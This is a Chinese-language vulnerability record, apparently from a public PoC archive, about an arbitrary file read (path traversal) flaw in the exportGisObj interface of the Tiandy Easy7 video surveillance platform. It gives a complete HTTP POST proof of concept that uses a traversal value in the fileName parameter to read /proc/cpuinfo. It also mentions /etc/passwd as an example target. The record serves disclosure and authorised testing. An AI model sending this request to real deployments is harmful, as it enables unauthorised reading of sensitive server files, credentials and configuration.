---
title: 天地伟业Easy7 exportGisObj 存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-10-15'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10266.html
biupoc_url: https://poc.biu.life/ti/XeGOU4bj0lhlTw7uEblfKugVSBchm8DAFm2fKom7XHbdqt9MkOdYMfR-S85glG7dpvcqJvwREVAZUuxcSnxSuu0wsK-r0LgT6IJ60AQeBkFyp-g7pfD6eQ
references:
- https://mrxn.net/jswz/easy7-gis-exportGisObj-file-read.html
- https://www.ddpoc.com/DVB-2025-10266.html
- https://www.gm7.org/archives/42323
- https://security.zone.ci/secarticles/wx/497700.html
- https://www.wlaqsys.com/archives/12675
- https://github.com/111ddea/test123/blob/master/%E5%A4%A9%E5%9C%B0%E4%BC%9F%E4%B8%9AEasy7-exportGisObj%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E5%88%A0%E9%99%A4%E6%BC%8F%E6%B4%9E.md
---

# 天地伟业Easy7 exportGisObj 存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XeGOU4bj0lhlTw7uEblfKugVSBchm8DAFm2fKom7XHbdqt9MkOdYMfR-S85glG7dpvcqJvwREVAZUuxcSnxSuu0wsK-r0LgT6IJ60AQeBkFyp-g7pfD6eQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-10-15
- **PoC 状态**：Public

## 描述

天地伟业Easy7视频监控管理平台在实现exportGisObj接口时，未对用户提交的文件路径参数进行有效校验，导致攻击者可以通过构造特定的HTTP请求，读取服务器任意文件内容。例如，攻击者可通过目录遍历（如../../../../etc/passwd）方式，获取系统敏感文件，进而导致敏感信息泄露，严重时可为进一步攻击（如获取口令、配置文件等）提供条件。

## PoC

```http
POST /Easy7/rest/gis/exportGisObj HTTP/1.1
Host: 
Accept-Encoding: gzip
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
Content-Length: 37
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Priority: u=0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0
X-Requested-With: XMLHttpRequest

fileName=../../../../../../proc/cpuinfo
```

独立文件：[`pocs/2025/2025_天地伟业easy7-exportgisobj-存在任意文件读取漏洞.http`](../../pocs/2025/2025_天地伟业easy7-exportgisobj-存在任意文件读取漏洞.http)


## 参考链接

- https://mrxn.net/jswz/easy7-gis-exportGisObj-file-read.html
- https://www.ddpoc.com/DVB-2025-10266.html
- https://www.gm7.org/archives/42323
- https://security.zone.ci/secarticles/wx/497700.html
- https://www.wlaqsys.com/archives/12675
- https://github.com/111ddea/test123/blob/master/%E5%A4%A9%E5%9C%B0%E4%BC%9F%E4%B8%9AEasy7-exportGisObj%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E5%88%A0%E9%99%A4%E6%BC%8F%E6%B4%9E.md
